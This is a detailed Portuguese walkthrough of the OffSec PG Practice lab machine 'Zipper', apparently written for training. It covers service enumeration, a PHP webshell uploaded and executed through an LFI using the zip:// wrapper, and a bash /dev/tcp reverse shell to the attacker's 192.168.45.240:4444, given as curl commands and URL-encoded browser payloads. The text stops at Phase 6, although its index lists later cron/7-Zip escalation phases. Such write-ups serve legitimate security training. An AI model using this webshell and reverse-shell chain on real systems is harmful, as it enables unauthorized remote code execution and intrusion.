---
tags:
  - offsec
  - pg-practice
  - linux
  - upload
  - lfi
  - rce
  - zip-wrapper
  - wildcard
  - 7zip
  - cron
alvo: 192.168.134.229
hostname: zipper
servico: Apache HTTP 2.4.41, OpenSSH 8.2p1
cve: nenhuma
nivel: intermediário
status: concluído
data: 2026-07-17
---

# Zipper — upload + `zip://` LFI/RCE + cron/7-Zip wildcard

## Como usar este documento

Este documento registra a exploração **real** da máquina `192.168.134.229` em ordem cronológica. Cada comando indica onde foi executado, mostra a saída realmente observada e explica o raciocínio que levou ao passo seguinte.

Os hashes das provas pertencem à sessão do laboratório de 17 de julho de 2026 e podem mudar quando a máquina for reiniciada. Os IPs também são os valores reais dessa sessão: o alvo era `192.168.134.229` e o atacante alcançava-o pela interface VPN `tun0`, com `192.168.45.240`.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`probe.php`).

## Índice

- [Como pensar: mapa mental da cadeia](#como-pensar-mapa-mental-da-cadeia)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Enumeração TCP](#fase-1--enumeração-tcp)
- [Fase 2 — Inspeção da aplicação e descoberta de rotas](#fase-2--inspeção-da-aplicação-e-descoberta-de-rotas)
- [Fase 3 — Teste e interpretação da LFI](#fase-3--teste-e-interpretação-da-lfi)
- [Fase 4 — Construção e upload do payload](#fase-4--construção-e-upload-do-payload)
- [Fase 5 — Inclusão pelo wrapper ZIP e RCE](#fase-5--inclusão-pelo-wrapper-zip-e-rce)
- [Alternativa didática — exploração web pelo navegador](#alternativa-didática--exploração-web-pelo-navegador)
- [Fase 6 — Reverse shell como www-data](#fase-6--reverse-shell-como-www-data)
- [Fase 7 — Enumeração local e tarefa cron](#fase-7--enumeração-local-e-tarefa-cron)
- [Fase 8 — Prova local](#fase-8--prova-local)
- [Fase 9 — Leitura arbitrária via wildcard e listfile](#fase-9--leitura-arbitrária-via-wildcard-e-listfile)
- [Fase 10 — Acesso root e prova final](#fase-10--acesso-root-e-prova-final)
- [Fase 11 — Validação de artefatos e limpeza](#fase-11--validação-de-artefatos-e-limpeza)
- [Troubleshooting](#troubleshooting)
- [Causas-raiz e correções](#causas-raiz-e-correções)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Auditoria obrigatória](#auditoria-obrigatória)

## Como pensar: mapa mental da cadeia

```text
Apache/80
   |
   +--> formulário aceita arquivos e cria uploads/upload_<timestamp>.zip
   |
   +--> index.php?file=home sugere inclusão de arquivo controlada por GET
              |
              +--> /etc/passwd direto retorna vazio
              |    (provável sufixo .php/restrição)
              |
              +--> zip://arquivo.zip#probe
                     lê probe.php de dentro do ZIP
                     e o interpretador PHP executa seu conteúdo
                              |
                              +--> system(cmd) -> RCE como www-data
                                         |
                                         +--> reverse shell
                                                |
                                                +--> /etc/crontab
                                                       |
                                                       +--> root: /opt/backup.sh
                                                              |
                                                              +--> 7za ... *.zip
                                                                     |
                                                                     +--> @root.zip -> /root/secret
                                                                            |
                                                                            +--> conteúdo vaza no log
                                                                                   |
                                                                                   +--> su root
```

O raciocínio central tem duas partes:

1. **Web:** o upload isolado apenas armazena/comprime; a LFI isolada não inclui `/etc/passwd`. Juntos, eles permitem colocar PHP dentro de um ZIP e pedir que o PHP abra o membro interno pelo wrapper `zip://`.
2. **Privilégio:** o cron não executa diretamente o conteúdo de um arquivo. O problema é a dupla interpretação do argumento `*.zip`: primeiro o shell expande o curinga; depois o 7-Zip trata qualquer nome iniciado por `@` como um arquivo contendo uma lista de entradas. Um link simbólico faz essa segunda leitura alcançar um arquivo de root.

Analogia: o ZIP funciona como uma pasta lacrada. A aplicação deixa o atacante entregar a pasta, e a LFI fornece a chave/endereço para o PHP abrir exatamente `probe.php` dentro dela. No cron, o shell entrega ao 7-Zip uma etiqueta chamada `@root.zip`; o 7-Zip entende `@` como “abra esta etiqueta e use seu conteúdo como lista”.

## Pré-requisitos

| Item | Valor/versão observada | Uso nesta exploração |
|---|---|---|
| Máquina atacante | Linux, diretório `/root/lab-192.168.134.229` | Execução de enumeração, criação do payload e listener |
| Alvo | `192.168.134.229` | Máquina autorizada do laboratório |
| Interface/IP de callback | `tun0` / `192.168.45.240` | Rota VPN efetivamente usada para alcançar o alvo |
| Porta de callback | TCP `4444` | Porta escolhida para o `nc`; não veio do alvo |
| `nmap` | 7.99 | Enumeração TCP e identificação de serviços |
| `curl` | instalado no atacante | Inspeção e envio das requisições HTTP |
| `feroxbuster` | 2.13.1 | Descoberta de conteúdo web |
| `zip` / `unzip` | instalados no atacante | Montagem e validação do artefato ZIP |
| `nc` | Netcat compatível com `-lvnp` | Listener da reverse shell |
| `python3` | presente no alvo | Criação de PTY para o `su` interativo |

## Fase 1 — Enumeração TCP

### Observação e hipótese

Só havia um IP. A primeira pergunta era: **quais serviços realmente estão expostos e qual deles corresponde ao cenário de upload?** Um scan de todas as portas evita assumir que a aplicação web está em 80 ou que não existe outro serviço administrativo.

### O que fazer — terminal do atacante em `/root`

**Objetivo:** usar o `nmap` para descobrir todas as portas TCP e, nas portas abertas, executar os scripts padrão e a detecção de versões.

```bash
mkdir -p /root/lab-192.168.134.229 && nmap -Pn -n -sC -sV -p- --min-rate 2500 -oA /root/lab-192.168.134.229/nmap-full 192.168.134.229
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `mkdir -p` | Cria o diretório e não falha se ele já existir | Separar os artefatos desta máquina |
| `&&` | Só executa o segundo comando se o primeiro terminar com sucesso | Evitar mandar a saída para um caminho inexistente |
| `-Pn` | Não depende de descoberta ICMP prévia | A VPN/lab pode filtrar ping |
| `-n` | Não resolve DNS | Evitar atraso e manter o IP explícito |
| `-sC` | Executa scripts NSE padrão | Obter títulos HTTP e chaves SSH sem uma segunda passagem |
| `-sV` | Faz detecção de serviço e versão | Identificar Apache e OpenSSH |
| `-p-` | Varre as 65.535 portas TCP | Não perder um serviço em porta não padrão |
| `--min-rate 2500` | Solicita pelo menos 2.500 pacotes por segundo | Acelerar a varredura no laboratório |
| `-oA .../nmap-full` | Salva nos formatos normal, XML e grepable | Preservar evidência para consulta posterior |
| `192.168.134.229` | IP de destino | Alvo autorizado fornecido para o laboratório |

### Saída obtida

```text
Nmap scan report for 192.168.134.229
Host is up (0.16s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Zipper
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### O que observar / decisão

- Há apenas SSH e HTTP.
- O título `Zipper` combina com uma aplicação que manipula arquivos ZIP.
- Ainda não havia credenciais para SSH. Logo, o próximo teste discriminante era inspecionar o HTML e os endpoints HTTP.

## Fase 2 — Inspeção da aplicação e descoberta de rotas

### 2.1 HTML e formulário

**Objetivo:** usar o `curl` para ver cabeçalhos e HTML bruto, porque isso revela método, nome do campo de upload e parâmetros sem depender do navegador.

```bash
curl -i http://192.168.134.229/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-i` | Inclui os cabeçalhos HTTP na saída | Confirmar status, servidor e tipo de conteúdo |
| URL com `/` | Solicita a raiz da aplicação | É a rota mostrada pelo título do Nmap |

### Saída obtida relevante

```html
HTTP/1.1 200 OK
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8

<a class="nav-link" href="/index.php?file=home">Home</a>
...
<form action="" method="post" enctype="multipart/form-data">
  <input type="file" class="custom-file-input" name="img[]" multiple>
</form>
```

> Saída truncada — a resposta real tinha 3.151 bytes. Acima estão os cabeçalhos e linhas que determinaram os próximos testes.

### O que observar

- `index.php?file=home` expõe um parâmetro GET chamado `file`, típico candidato a inclusão dinâmica.
- `method="post"` e `multipart/form-data` indicam upload HTTP.
- O campo efetivo é `img[]`; os colchetes permitem múltiplos arquivos.
- `action=""` significa que o POST volta para a própria URL atual.

### 2.2 Primeira enumeração e falha de wordlist

**Objetivo:** introduzir o `feroxbuster` para descobrir caminhos que não estão todos ligados no HTML.

```bash
feroxbuster -u http://192.168.134.229/ -x php,txt,html,zip -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 30 --depth 2 --filter-status 404
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-u` | Define a URL-base | Aponta para o Apache descoberto |
| `-x php,txt,html,zip` | Testa extensões além do nome puro | Cobrir scripts PHP, texto, HTML e ZIP |
| `-w` | Escolhe a wordlist | A primeira tentativa usou um caminho comum do SecLists |
| `-t 30` | Usa 30 workers | Paralelismo moderado para o lab |
| `--depth 2` | Permite recursão por dois níveis | Investigar diretórios encontrados |
| `--filter-status 404` | Remove respostas 404 | Destacar conteúdo existente |

### Saída obtida

```text
Could not open /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
```

### Troubleshooting real

A ferramenta não varreu o site: a wordlist indicada não existia nessa instalação. O caminho foi corrigido após procurar as listas disponíveis.

**Objetivo:** usar `rg` para enumerar rapidamente arquivos sob `/usr/share` e filtrar nomes de wordlists adequadas.

```bash
rg --files /usr/share 2>/dev/null | rg '/(directory-list-2\.3-medium|common\.txt|raft-medium-directories\.txt)$' | head -20
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `rg --files /usr/share` | Lista arquivos recursivamente sob `/usr/share` | Descobrir os caminhos realmente instalados |
| `2>/dev/null` | Descarta erros de diretórios inacessíveis | Manter somente nomes úteis |
| primeiro `|` | Envia a lista ao segundo `rg` | Filtrar sem criar arquivo temporário |
| regex entre aspas | Aceita três nomes conhecidos de wordlist | Encontrar uma alternativa apropriada |
| `\.` | Representa ponto literal na regex | Não deixar `.` casar com qualquer caractere |
| `$` | Exige que o nome esteja no fim do caminho | Evitar arquivos com sufixos diferentes |
| segundo `|` | Envia resultados ao `head` | Limitar a listagem |
| `head -20` | Mostra no máximo vinte caminhos | Evitar uma saída longa |

### Saída obtida

```text
/usr/share/wfuzz/wordlist/general/common.txt
/usr/share/dirb/wordlists/common.txt
/usr/share/fern-wifi-cracker/extras/wordlists/common.txt
/usr/share/feroxbuster/raft-medium-directories.txt
/usr/share/seclists/Discovery/Web-Content/common.txt
/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
```

Com o caminho real em mãos, o `feroxbuster` foi executado novamente:

```bash
feroxbuster -u http://192.168.134.229/ -x php,txt,html,zip -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -t 30 --depth 2 --filter-status 404
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-u` | Define a URL-base | Manter o mesmo alvo da tentativa anterior |
| `-x php,txt,html,zip` | Testa quatro extensões | Cobrir os tipos relevantes da aplicação |
| `-w ...raft-medium-directories.txt` | Usa a wordlist encontrada pelo comando anterior | Corrigir a falha sem adivinhar outro caminho |
| `-t 30` | Usa 30 workers | Paralelismo moderado para o laboratório |
| `--depth 2` | Faz recursão por dois níveis | Alcançar conteúdo abaixo de diretórios descobertos |
| `--filter-status 404` | Filtra respostas inexistentes | Destacar rotas válidas |

A varredura encontrou:

```text
200 GET http://192.168.134.229/style.css
200 GET http://192.168.134.229/index.php
301 GET http://192.168.134.229/uploads => http://192.168.134.229/uploads/
200 GET http://192.168.134.229/home.php
200 GET http://192.168.134.229/upload.php
```

> Saída truncada — a varredura real foi interrompida manualmente depois que as rotas relevantes apareceram. O comando composto digitado naquele momento tinha um `curl` após `&&`, mas essa parte **não chegou a executar** por causa da interrupção e, por isso, não é apresentada como passo executado. O teste LFI foi rodado separadamente na fase seguinte.

### Decisão

`/uploads/` confirma um local previsível para os arquivos gerados. `home.php` também sugere que `file=home` recebe o sufixo `.php` antes da inclusão, hipótese testada na fase seguinte.

## Fase 3 — Teste e interpretação da LFI

### Hipótese

Se `file` fosse incluído sem tratamento, subir diretórios até `/etc/passwd` deveria devolver seu conteúdo. Se a resposta ficasse vazia, uma explicação provável seria a concatenação de `.php`, transformando o caminho em `/etc/passwd.php`.

### O que fazer — terminal do atacante

**Objetivo:** usar novamente o `curl`, agora como teste discriminante do parâmetro `file`.

```bash
curl -sS -i 'http://192.168.134.229/index.php?file=../../../../etc/passwd' | sed -n '1,140p'
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | Oculta progresso, mas mantém erros | Deixar a resposta legível sem esconder falhas |
| URL entre aspas simples | Impede interpretação dos caracteres especiais pelo shell | Enviar a query string literalmente |
| `../../../../etc/passwd` | Sobe diretórios e aponta para arquivo conhecido | Testar leitura local fora do document root |
| `|` | Envia a saída do `curl` para o `sed` | Limitar a visualização da resposta |
| `sed -n '1,140p'` | Imprime apenas as linhas 1 a 140 | Evitar despejo desnecessário de HTML |

### Saída obtida

```text
HTTP/1.1 200 OK
Date: Fri, 17 Jul 2026 17:46:23 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Length: 0
Content-Type: text/html; charset=UTF-8
```

### O que observar / decisão

O status `200` com `Content-Length: 0` não provou leitura de `/etc/passwd`. Porém, o link `file=home` e a existência de `home.php` continuavam compatíveis com inclusão acrescida de `.php`. A pergunta ofensiva passou a ser: **há um wrapper que aceite um caminho terminado em um membro PHP mesmo quando o código acrescenta `.php`?** O wrapper `zip://arquivo.zip#nome` satisfaz essa estrutura: o sufixo pode completar o membro `nome.php` dentro do arquivo.

## Fase 4 — Construção e upload do payload

### 4.1 Artefato PHP

O arquivo foi criado **na máquina atacante**, por uma operação de patch do workspace, no caminho absoluto:

`/root/lab-192.168.134.229/probe.php`

Conteúdo integral realmente usado:

```php
<?php echo "ZIP_RCE_OK\n"; if (isset($_GET['cmd'])) { system($_GET['cmd']); } ?>
```

Interpretação linha a linha:

| Elemento | Função |
|---|---|
| `echo "ZIP_RCE_OK\n"` | Marcador inequívoco de que o membro PHP foi interpretado |
| `isset($_GET['cmd'])` | Só tenta executar se a query string contém `cmd` |
| `system(...)` | Entrega o valor de `cmd` ao shell do alvo e devolve a saída |
| `?>` | Fecha o bloco PHP |

Fluxo de interpretação:

```text
shell atacante -> curl -> parâmetro HTTP cmd -> $_GET['cmd'] no PHP -> system() -> /bin/sh no alvo
```

### 4.2 Primeira tentativa: enviar um ZIP já pronto

**Objetivo:** usar `zip` para empacotar o PHP e `curl -F` para observar como a aplicação trata um ZIP recebido.

```bash
zip -j probe.zip probe.php && curl -sS -i -F 'img[]=@probe.zip;type=application/zip' http://192.168.134.229/
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `zip -j probe.zip probe.php` | Cria `probe.zip` sem guardar diretórios internos | Fazer o membro chamar-se apenas `probe.php` |
| `&&` | Só envia se a criação do ZIP funcionar | Não fazer upload de artefato ausente |
| `curl -F` | Monta um POST `multipart/form-data` | Reproduzir o formulário HTML |
| `img[]=@probe.zip` | Envia o arquivo local no campo real `img[]` | Nome obtido no HTML |
| `type=application/zip` | Define o MIME da parte | Representar o arquivo como ZIP |
| `-i` | Mostra cabeçalhos e corpo | Observar status e link criado |

### Saída obtida relevante

```text
  adding: probe.php (deflated 12%)
HTTP/1.1 200 OK
...
Files uploaded successfully and compressed into a zip format
<a href="uploads/upload_1784310406.zip" target="__blank">Click here to download the zip file</a>
```

> Saída truncada — a resposta real tinha 3.460 bytes de HTML.

### Resultado e correção

A aplicação **sempre** cria um ZIP novo. Portanto, enviar `probe.zip` produziu um ZIP externo contendo outro ZIP; o membro PHP não ficou no primeiro nível esperado pelo wrapper. Essa técnica foi tentada, mas **não concluiu a cadeia**.

A correção foi enviar diretamente `probe.php`, deixando a própria aplicação produzir o ZIP malicioso utilizável:

```bash
curl -sS -F 'img[]=@probe.php;type=application/octet-stream' http://192.168.134.229/ | grep -oE 'uploads/upload_[0-9]+\.zip'
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-F 'img[]=@probe.php;...'` | Envia o PHP cru pelo campo de upload | Fazer o PHP ficar na raiz do ZIP criado pelo servidor |
| `application/octet-stream` | MIME genérico binário | Não depender de `application/x-php` |
| `|` | Passa o HTML ao filtro seguinte | Extrair apenas o caminho gerado |
| `grep -oE` | Imprime somente o trecho que casa com regex estendida | Recuperar o nome com timestamp sem inventá-lo |
| `[0-9]+` | Um ou mais dígitos | Capturar o timestamp variável gerado pelo servidor |
| `\.` | Ponto literal na expressão regular | Não tratar o ponto como curinga de regex |

### Saída obtida

```text
uploads/upload_1784310421.zip
```

### Tentativa-e-erro adicional

Antes do `grep`, o mesmo pipeline foi tentado com `rg`, mas retornou:

```text
zsh:1: command not found: rg
curl: Failed writing body
```

O filtro foi trocado por `grep`, disponível naquele shell, e o upload seguinte gerou o caminho acima. Isso explica por que o timestamp utilizável foi descoberto pelo output em vez de ser um “número mágico”.

## Fase 5 — Inclusão pelo wrapper ZIP e RCE

### Hipótese e teste discriminante

O ZIP utilizável e o nome interno `probe.php` já existiam. Faltava determinar se a aplicação aceitava caminho relativo ou absoluto no wrapper e confirmar que `#probe` viraria `probe.php` após o sufixo da aplicação.

### O que fazer — terminal do atacante

**Objetivo:** usar três requisições `curl` comparáveis para separar “wrapper relativo”, “wrapper absoluto” e “caminho sem wrapper”.

```bash
for candidate in 'zip://uploads/upload_1784310421.zip%23probe' 'zip:///var/www/html/uploads/upload_1784310421.zip%23probe' 'uploads/upload_1784310421.zip%23probe'; do printf '%s => ' "$candidate"; curl -sS "http://192.168.134.229/index.php?file=$candidate&cmd=id" | grep -Eo 'ZIP_RCE_OK|uid=[^<]+' | tr '\n' ' '; printf '\n'; done
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `for ...; do ...; done` | Repete o bloco para cada candidato | Comparar três formas sem mudar o restante do teste |
| `%23` | Codificação URL de `#` | Impedir que o navegador/cliente trate `#probe` como fragmento local |
| `zip://` | Wrapper PHP para acessar membro de arquivo ZIP | Fazer a inclusão alcançar `probe.php` dentro do ZIP |
| `cmd=id` | Argumento enviado a `system()` | Produzir uma confirmação segura de identidade |
| `;` | Separa comandos sequenciais | Montar cada iteração do laço |
| `"$candidate"` | Expande o valor atual preservando-o como um argumento | Inserir cada caminho na URL |
| `| grep -Eo` | Filtra marcadores e identidade | Remover o HTML da aplicação |
| `[^<]+` | Captura até o próximo `<` | Parar antes de tags HTML |
| `| tr '\n' ' '` | Troca quebras de linha por espaços | Exibir cada resultado na mesma linha |

### Saída obtida

```text
zip://uploads/upload_1784310421.zip%23probe => ZIP_RCE_OK uid=33(www-data) gid=33(www-data) groups=33(www-data)
zip:///var/www/html/uploads/upload_1784310421.zip%23probe => ZIP_RCE_OK uid=33(www-data) gid=33(www-data) groups=33(www-data)
uploads/upload_1784310421.zip%23probe =>
```

### O que observar / decisão

- As formas relativa e absoluta com `zip://` executaram o PHP.
- Sem o wrapper, nada foi executado.
- `uid=33(www-data)` confirmou RCE no contexto do Apache.

A cadeia web concluída foi, portanto, **upload do PHP -> ZIP produzido pelo servidor -> LFI via wrapper `zip://` -> PHP `system()`**.

## Alternativa didática — exploração web pelo navegador

> **Não executado nesta máquina — alternativa didática**

> Os valores ambientais usados nesta alternativa foram descobertos no fluxo real pela consulta de rota. **→ ver Fase 6.1 antes de montar seu callback.** A referência explícita evita tratar `tun0`, `192.168.45.240` ou `4444` como valores universais.

Esta seção ensina a reproduzir pelo navegador a parte web já validada com `curl`. Ela não substitui a cronologia nem representa um segundo teste realizado durante esta sessão. Os resultados indicados como “esperados” derivam do mesmo endpoint e payload que foram efetivamente validados na Fase 5.

### Visão do fluxo no navegador

```text
Editor no atacante
  -> cria probe.php
  -> navegador abre http://192.168.134.229/
  -> botão Choose File seleciona probe.php
  -> botão Upload envia multipart/form-data
  -> página devolve link uploads/upload_<timestamp>.zip
  -> barra de endereços pede index.php?file=zip://...%23probe&cmd=id
  -> PHP abre probe.php dentro do ZIP e executa id
```

### Passo 1 — criar o arquivo que será selecionado

Na máquina atacante, abra um editor de texto, cole exatamente o conteúdo abaixo e salve como `/root/lab-192.168.134.229/probe.php`:

```php
<?php echo "ZIP_RCE_OK\n"; if (isset($_GET['cmd'])) { system($_GET['cmd']); } ?>
```

| Trecho | O que o servidor fará |
|---|---|
| `<?php ... ?>` | Entregará o conteúdo ao interpretador PHP quando ocorrer a inclusão |
| `echo "ZIP_RCE_OK\n"` | Mostrará um marcador visual na página |
| `$_GET['cmd']` | Lerá o parâmetro `cmd` da URL |
| `system(...)` | Executará esse valor pelo shell do servidor |

Não salve como `probe.php.txt`. Em editores gráficos que acrescentam extensão automaticamente, selecione “todos os arquivos” e confirme o nome completo. O payload deve ficar no atacante até ser escolhido no formulário; não é necessário criar `probe.zip`, porque a aplicação fará essa compactação.

### Passo 2 — abrir o formulário e inspecionar o upload

1. Abra `http://192.168.134.229/`.
2. Confirme o título **Zipper** e a seção **Create Zip File of Multiple Uploaded Files**.
3. Clique em **Choose File**.
4. Selecione `/root/lab-192.168.134.229/probe.php`.
5. Clique em **Upload**.

Se quiser observar o transporte:

1. Antes do upload, pressione `F12` ou `Ctrl+Shift+I` para abrir as ferramentas de desenvolvedor.
2. Entre na aba **Network/Rede**.
3. Ative **Preserve log/Preservar registro**.
4. Faça o upload.
5. Clique na requisição `index.php` ou `/` e abra **Payload/Request**.

O que conferir na requisição:

| Campo | Valor que deve aparecer | Significado |
|---|---|---|
| Método | `POST` | O navegador enviou os dados no corpo HTTP |
| Content-Type | `multipart/form-data; boundary=...` | O navegador separou o arquivo em uma parte multipart |
| Nome da parte | `img[]` | É o nome exigido pelo formulário |
| Filename | `probe.php` | O PHP cru, e não um ZIP aninhado, foi enviado |

### Passo 3 — copiar o nome gerado, sem adivinhar

Após o upload, a página deve mostrar a mensagem **Files uploaded successfully and compressed into a zip format** e um link **Click here to download the zip file**.

Clique com o botão direito no link e escolha **Copiar endereço do link**. Na sessão documentada, o valor real foi:

```text
http://192.168.134.229/uploads/upload_1784310421.zip
```

Em uma nova sessão, o número muda. Use sempre o endereço que o seu navegador mostrar; ele é o timestamp criado pelo servidor. Abrir esse link diretamente apenas baixa/exibe o ZIP e **não** executa o PHP.

### Passo 4 — montar a URL de inclusão

Para o arquivo real desta sessão, cole na barra de endereços:

```text
http://192.168.134.229/index.php?file=zip://uploads/upload_1784310421.zip%23probe&cmd=id
```

| Parte da URL | Significado |
|---|---|
| `/index.php` | Script vulnerável que processa `file` |
| `?` | Inicia a query string |
| `file=` | Parâmetro que seleciona o arquivo incluído |
| `zip://` | Pede ao PHP que abra um membro dentro de um ZIP |
| `uploads/upload_1784310421.zip` | Arquivo produzido pelo servidor nesta sessão |
| `%23` | `#` codificado; separa o ZIP do nome do membro sem virar fragmento do navegador |
| `probe` | Nome do membro sem `.php`; a aplicação completa o sufixo |
| `&` | Separa o segundo parâmetro HTTP |
| `cmd=id` | Comando simples entregue à webshell |

O conteúdo esperado na página inclui o marcador e a identidade já observados no teste real por `curl`:

```text
ZIP_RCE_OK
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Se o navegador transformar ou esconder parte da URL, abra DevTools -> **Network**, clique na requisição e confira em **Headers** a **Request URL** completa. O ponto crítico é que o separador interno chegue como `%23`; um `#` cru normalmente é tratado pelo navegador como fragmento e não é enviado ao servidor.

### Passo 5 — executar comandos curtos pela barra de endereços

Troque apenas o valor após `cmd=`. Exemplos de navegação didática:

```text
http://192.168.134.229/index.php?file=zip://uploads/upload_1784310421.zip%23probe&cmd=whoami
http://192.168.134.229/index.php?file=zip://uploads/upload_1784310421.zip%23probe&cmd=pwd
```

Cada atualização da página faz uma nova requisição e executa o comando no alvo. Use comandos curtos e não destrutivos nessa confirmação; espaços, `&`, `>`, `#`, aspas e barras precisam de URL encoding para não mudarem a estrutura da query string.

### Passo 6 — obter shell interativa mantendo o navegador como gatilho

O navegador pode disparar a conexão, mas ainda é necessário um listener em um terminal atacante. Primeiro descubra seu IP de VPN como mostrado na Fase 6 e inicie o listener na porta escolhida. Depois, com o listener aguardando, use a URL abaixo como **modelo didático já percent-encoded** para o IP real desta sessão:

```text
http://192.168.134.229/index.php?file=zip://uploads/upload_1784310421.zip%23probe&cmd=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.45.240%2F4444%200%3E%261%27
```

| Sequência codificada | Valor após decodificação | Motivo da codificação |
|---|---|---|
| `%20` | espaço | Preservar os argumentos na URL |
| `%27` | aspa simples | Manter a string entregue a `bash -c` |
| `%3E` | `>` | Não deixar o caractere ser alterado pelo transporte |
| `%26` | `&` | Impedir que vire separador de parâmetro HTTP |
| `%2F` | `/` | Preservar caminhos como `/dev/tcp` |

O payload que o PHP entregará ao shell após a decodificação é:

```text
bash -c 'bash -i >& /dev/tcp/192.168.45.240/4444 0>&1'
```

Fluxo das camadas:

```text
barra de endereços
  -> navegador envia percent-encoding
  -> servidor HTTP decodifica a query
  -> PHP coloca cmd em $_GET
  -> system() inicia /bin/sh
  -> bash -c interpreta redirecionamentos
  -> conexão TCP chega ao nc do atacante
```

Ao carregar a URL, a aba pode ficar aguardando indefinidamente. Isso é esperado: o processo HTTP está ligado à reverse shell. A evidência útil aparece no listener, não necessariamente na página.

### Diagnóstico pelo navegador

| Sintoma | O que verificar |
|---|---|
| Página vazia no teste de `id` | Confirme o nome do ZIP copiado e se usou `%23probe`, sem `.php` duplicado |
| O ZIP baixa em vez de executar | Você abriu `/uploads/...zip`; use `/index.php?file=zip://...` |
| O servidor procura só o ZIP, sem o membro | Verifique se `#` chegou como `%23` na Request URL |
| Upload gera ZIP contendo outro ZIP | Foi selecionado `probe.zip`; selecione `probe.php` cru |
| Marcador aparece, mas comando não | Confirme `&cmd=id` e se o navegador não converteu `&` em outro contexto |
| Reverse shell não conecta | Confira a rota/IP VPN, listener em `4444`, percent-encoding e firewall local |
| Aba fica carregando após payload reverso | Olhe o terminal do listener; isso pode indicar que a shell está ativa |

Essa alternativa termina no mesmo contexto `www-data`. A enumeração do cron e a escalada continuam no terminal da reverse shell, conforme as Fases 7 a 10.

## Fase 6 — Reverse shell como www-data

### 6.1 Origem verificável do IP de callback

**Objetivo:** usar `ip` para identificar a interface e o endereço que a rota até o alvo realmente seleciona.

```bash
ip -br addr | grep -vE '^(lo|docker|br-|veth)' && ip route get 192.168.134.229
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `ip -br addr` | Lista interfaces em formato resumido | Ver endereços locais sem saída extensa |
| `| grep -vE` | Remove linhas que casam com a regex | Ocultar loopback e bridges não relevantes |
| `&&` | Só consulta a rota se a listagem funcionar | Manter a checagem encadeada |
| `ip route get` | Pergunta ao kernel qual rota seria usada | Escolher o IP de origem correto para o callback |

### Saída obtida relevante

```text
wlan0  UP       192.168.15.6/24 ...
tun0   UNKNOWN  192.168.45.240/24 ...
192.168.134.229 via 192.168.45.254 dev tun0 src 192.168.45.240 uid 0
```

> Saída truncada — foram omitidos endereços IPv6 e interfaces VMware. A linha de rota é integral.

### Decisão

O kernel escolheu `dev tun0 src 192.168.45.240`. Portanto, `192.168.45.240` — e não o endereço Wi-Fi — foi usado no payload. A porta `4444` foi uma escolha local livre para o listener.

### 6.2 Listener

**Objetivo:** usar `nc` para aceitar uma conexão TCP e anexar sua entrada/saída ao terminal atacante.

```bash
nc -lvnp 4444
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-l` | Coloca o Netcat em escuta | Receber a conexão do alvo |
| `-v` | Exibe detalhes da conexão | Registrar IP e porta de origem |
| `-n` | Não resolve nomes | Evitar DNS e mostrar IPs reais |
| `-p 4444` | Define a porta local | Coincidir com o payload enviado depois |

### Saída antes do callback

```text
listening on [any] 4444 ...
```

Os três pontos dessa linha são texto literal emitido pelo `nc`; não representam saída omitida.

### 6.3 Transporte HTTP do payload

O comando abaixo foi executado **no terminal atacante**. O `curl` transporta a string; o `system()` do `probe.php` entrega-a ao Bash no alvo.

**Payload executado no alvo — não executar isoladamente no atacante:** `bash -c 'bash -i >& /dev/tcp/192.168.45.240/4444 0>&1'`.

```bash
curl -sS -G 'http://192.168.134.229/index.php' --data-urlencode 'file=zip://uploads/upload_1784310421.zip#probe' --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/192.168.45.240/4444 0>&1'"
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-G` | Coloca os dados fornecidos na query string GET | A webshell lê `$_GET['cmd']` |
| `--data-urlencode` | Codifica caracteres especiais com segurança | Preservar `#`, espaços, aspas e redirecionamentos |
| `file=zip://...#probe` | Seleciona `probe.php` dentro do ZIP | Reusar o vetor RCE validado |
| `cmd=...` | Entrega o comando à webshell | Acionar a reverse shell |
| `bash -c` | Abre nova camada Bash para interpretar a string | Fazer os redirecionamentos ocorrerem no alvo |
| `bash -i` | Cria Bash interativo | Receber prompt e executar enumeração |
| `>& /dev/tcp/.../4444` | Conecta stdout e stderr ao socket TCP do Bash | Enviar saída ao listener |
| `0>&1` | Liga stdin ao mesmo descritor da conexão | Permitir comandos do atacante |

### Callback bruto observado no listener

```text
connect to [192.168.45.240] from (UNKNOWN) [192.168.134.229] 52650
bash: cannot set terminal process group (961): Inappropriate ioctl for device
bash: no job control in this shell
www-data@zipper:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@zipper:/var/www/html$ whoami
www-data
www-data@zipper:/var/www/html$ pwd
/var/www/html
```

### O que observar

